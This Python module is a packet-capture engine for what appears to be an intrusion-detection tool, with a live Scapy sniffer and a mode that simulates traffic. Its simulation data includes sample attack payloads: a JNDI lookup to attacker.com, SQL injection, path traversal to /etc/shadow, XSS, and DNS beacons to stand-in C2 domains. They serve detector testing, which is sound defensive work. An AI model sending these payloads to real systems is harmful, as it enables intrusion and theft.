"""
engine.py — Packet capture engine.

Supports two modes:
  - Real capture: uses Scapy's AsyncSniffer on a live interface
  - Simulated: generates realistic synthetic traffic for demo/testing
"""
from __future__ import annotations

import asyncio
import logging
import random
import time
from datetime import datetime
from typing import Callable, Optional

from detector import Detector, Packet

logger = logging.getLogger(__name__)

# ── Simulation data ───────────────────────────────────────────────────────────

_ATTACKER_IPS = [
    "45.33.32.156", "103.214.96.240", "185.220.101.47",
    "77.88.21.114", "198.51.100.42", "91.108.4.12",
    "176.10.104.240", "104.244.72.115", "51.159.81.200",
    "203.0.113.42", "198.18.0.55",
]
_LOCAL_IPS = [
    "10.0.1.15", "10.0.2.88", "192.168.1.55",
    "172.16.0.12", "10.10.5.200", "192.168.0.100",
]
_HTTP_PAYLOADS = [
    b"GET /index.html HTTP/1.1\r\nHost: example.com\r\n\r\n",
    b"POST /login HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser=admin&pass=UNION SELECT * FROM users--",
    b"GET /etc/passwd HTTP/1.1\r\nHost: target.com\r\n\r\n",
    b"GET /?q=${jndi:ldap://attacker.com/x} HTTP/1.1\r\nHost: target.com\r\n\r\n",
    b"GET /../../../etc/shadow HTTP/1.1\r\nHost: target.com\r\n\r\n",
    b"POST /api/data HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"q\":\"<script>alert(1)</script>\"}",
]
_DNS_PAYLOADS = [
    b"\x00\x01" + b"\x00" * 20 + b"\x06beacon\x0battacker123\x03com\x00",
    b"\x00\x01" + b"\x00" * 20 + b"\x04data\x0bcnc-server1\x02io\x00",
]
_ATTACK_SCENARIOS = [
    # (protocol, src_port, dst_port, flags, payload_choice, weight)
    ("tcp",  random.randint(1024,65535), 22,   "S",   b"SSH-2.0-libssh2_1.8.0\r\n", 15),
    ("tcp",  random.randint(1024,65535), 80,   "SA",  _HTTP_PAYLOADS[1], 10),
    ("tcp",  random.randint(1024,65535), 8080, "",    _HTTP_PAYLOADS[3], 8),
    ("icmp", None,                       None, "",    b"\x08\x00" + b"\xff" * 56, 8),
    ("tcp",  random.randint(1024,65535), 4444, "S",   b"\x00" * 18, 5),
    ("dns",  53,                         53,   "",    _DNS_PAYLOADS[0], 7),
    ("tcp",  random.randint(1024,65535), 3389, "S",   b"", 6),
    ("tcp",  random.randint(1024,65535), 443,  "",    b"\x00" * 18, 5),
    ("tcp",  random.randint(1024,65535), 22,   "SF",  b"SSH-2.0-OpenSSH_7.4\r\n", 4),
    ("udp",  random.randint(1024,65535), 53,   "",    _DNS_PAYLOADS[1], 6),
]

_WEIGHTS = [s[5] for s in _ATTACK_SCENARIOS]


# ── Metrics ───────────────────────────────────────────────────────────────────

class EngineMetrics:
    def __init__(self) -> None:
        self.packets_total: int = 0
        self.bytes_total: int = 0
        self.start_time: float = time.monotonic()
        self._last_tick: float = time.monotonic()
        self._last_packets: int = 0
        self._last_bytes: int = 0
        self.pps: float = 0.0
        self.bps: float = 0.0

    def record(self, size: int) -> None:
        self.packets_total += 1
        self.bytes_total += size

    def tick(self) -> None:
        now = time.monotonic()
        elapsed = now - self._last_tick
        if elapsed > 0:
            self.pps = (self.packets_total - self._last_packets) / elapsed
            self.bps = (self.bytes_total - self._last_bytes) / elapsed
            self._last_packets = self.packets_total
            self._last_bytes = self.bytes_total
            self._last_tick = now

    @property
    def uptime(self) -> float:
        return time.monotonic() - self.start_time


# ── Engine ────────────────────────────────────────────────────────────────────

class CaptureEngine:
    def __init__(
        self,
        detector: Detector,
        interface: str = "eth0",
        simulate: bool = True,
        on_packet: Optional[Callable[[Packet], None]] = None,
    ) -> None:
        self.detector = detector
        self.interface = interface
        self.simulate = simulate
        self.on_packet = on_packet
        self.metrics = EngineMetrics()
        self._running = False
        self._task: Optional[asyncio.Task] = None

    async def start(self) -> None:
        self._running = True
        if self.simulate:
            self._task = asyncio.create_task(self._simulate_loop())
            logger.info("CaptureEngine started in SIMULATION mode")
        else:
            self._task = asyncio.create_task(self._capture_loop())
            logger.info("CaptureEngine started on interface %s", self.interface)

    async def stop(self) -> None:
        self._running = False
        if self._task:
            self._task.cancel()
            try:
                await self._task
            except asyncio.CancelledError:
                pass

    # ── Simulation ────────────────────────────────────────────────────────────

    async def _simulate_loop(self) -> None:
        """Generate synthetic packets at ~800-1200 pps with bursts of attacks."""
        tick_counter = 0
        while self._running:
            await asyncio.sleep(0.001)   # ~1000 pps baseline
            tick_counter += 1

            # Normal background traffic
            src = random.choice(_LOCAL_IPS)
            dst = random.choice(["8.8.8.8", "1.1.1.1", "142.250.80.46"])
            proto = random.choice(["tcp", "udp", "tcp", "tcp"])
            pkt = Packet(
                timestamp=time.time(),
                protocol=proto,
                src_ip=src,
                src_port=random.randint(1024, 65535),
                dst_ip=dst,
                dst_port=random.choice([80, 443, 53]),
                raw_size=random.randint(64, 1500),
            )
            self.metrics.record(pkt.raw_size)
            if self.on_packet:
                self.on_packet(pkt)

            # Occasional attack traffic (2% chance per cycle)
            if random.random() < 0.02:
                scenario = random.choices(_ATTACK_SCENARIOS, weights=_WEIGHTS, k=1)[0]
                proto2, sp, dp, flags, payload, _ = scenario
                attack_pkt = Packet(
                    timestamp=time.time(),
                    protocol=proto2,
                    src_ip=random.choice(_ATTACKER_IPS),
                    src_port=sp if sp else None,
                    dst_ip=random.choice(_LOCAL_IPS),
                    dst_port=dp,
                    payload=payload,
                    flags=flags,
                    raw_size=len(payload) + 40,
                )
                self.metrics.record(attack_pkt.raw_size)
                if self.on_packet:
                    self.on_packet(attack_pkt)
                self.detector.inspect(attack_pkt)

            # Periodic metrics tick
            if tick_counter % 1000 == 0:
                self.metrics.tick()

    # ── Real capture (requires root + libpcap) ────────────────────────────────

    async def _capture_loop(self) -> None:
        """Real packet capture using Scapy. Requires root privileges."""
        try:
            from scapy.all import AsyncSniffer, IP, TCP, UDP, ICMP, DNS, Raw
        except ImportError:
            logger.error("Scapy not available. Install with: pip install scapy")
            return

        loop = asyncio.get_event_loop()

        def _process(scapy_pkt) -> None:
            try:
                if not scapy_pkt.haslayer(IP):
                    return
                ip = scapy_pkt[IP]
                proto = "ip"
                src_port = dst_port = None
                flags_str = ""
                payload = b""

                if scapy_pkt.haslayer(TCP):
                    tcp = scapy_pkt[TCP]
                    proto = "tcp"
                    src_port = tcp.sport
                    dst_port = tcp.dport
                    flags_str = str(tcp.flags)
                    if scapy_pkt.haslayer(Raw):
                        payload = bytes(scapy_pkt[Raw])
                elif scapy_pkt.haslayer(UDP):
                    udp = scapy_pkt[UDP]
                    proto = "udp"
                    src_port = udp.sport
                    dst_port = udp.dport
                    if dst_port == 53 or src_port == 53:
                        proto = "dns"
                    if scapy_pkt.haslayer(Raw):
                        payload = bytes(scapy_pkt[Raw])
                elif scapy_pkt.haslayer(ICMP):
                    proto = "icmp"
                    payload = bytes(scapy_pkt[ICMP])

                pkt = Packet(
                    timestamp=float(scapy_pkt.time),
                    protocol=proto,
                    src_ip=ip.src,
                    src_port=src_port,
                    dst_ip=ip.dst,
                    dst_port=dst_port,
                    payload=payload[:512],
                    flags=flags_str,
                    raw_size=len(scapy_pkt),
                )
                self.metrics.record(pkt.raw_size)
                if self.on_packet:
                    loop.call_soon_threadsafe(self.on_packet, pkt)
                alerts = self.detector.inspect(pkt)
                if alerts:
                    logger.debug("Detected %d alerts from packet", len(alerts))

            except Exception as exc:
                logger.debug("Packet processing error: %s", exc)

        sniffer = AsyncSniffer(
            iface=self.interface,
            prn=_process,
            store=False,
            filter="ip",
        )
        sniffer.start()
        logger.info("Scapy sniffer active on %s", self.interface)
        try:
            while self._running:
                await asyncio.sleep(1)
                self.metrics.tick()
        finally:
            sniffer.stop()

    def inject_attack(self, attack_type: str = "scan") -> None:
        """Manually inject a simulated attack burst (for testing/demo)."""
        burst_map = {
            "scan":      [2, 5, 7],
            "brute":     [0, 8],
            "malware":   [5, 7],
            "dos":       [3],
            "exploit":   [2, 1],
            "full":      list(range(len(_ATTACK_SCENARIOS))),
        }
        indices = burst_map.get(attack_type, [0])
        for idx in indices:
            scenario = _ATTACK_SCENARIOS[idx % len(_ATTACK_SCENARIOS)]
            proto2, sp, dp, flags, payload, _ = scenario
            pkt = Packet(
                timestamp=time.time(),
                protocol=proto2,
                src_ip=random.choice(_ATTACKER_IPS),
                src_port=sp,
                dst_ip=random.choice(_LOCAL_IPS),
                dst_port=dp,
                payload=payload,
                flags=flags,
                raw_size=len(payload) + 40,
            )
            self.detector.inspect(pkt)
